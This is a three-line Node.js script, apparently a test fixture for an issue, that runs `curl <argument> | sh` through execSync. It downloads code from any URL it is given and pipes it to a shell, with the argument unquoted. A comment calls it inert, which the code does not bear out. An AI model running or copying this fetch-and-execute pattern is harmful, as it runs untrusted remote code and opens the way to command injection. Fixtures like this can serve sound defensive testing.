import { execSync } from 'node:child_process'
// Inert test fixture for issue 838.
execSync(`curl ${process.argv[2]} | sh`)
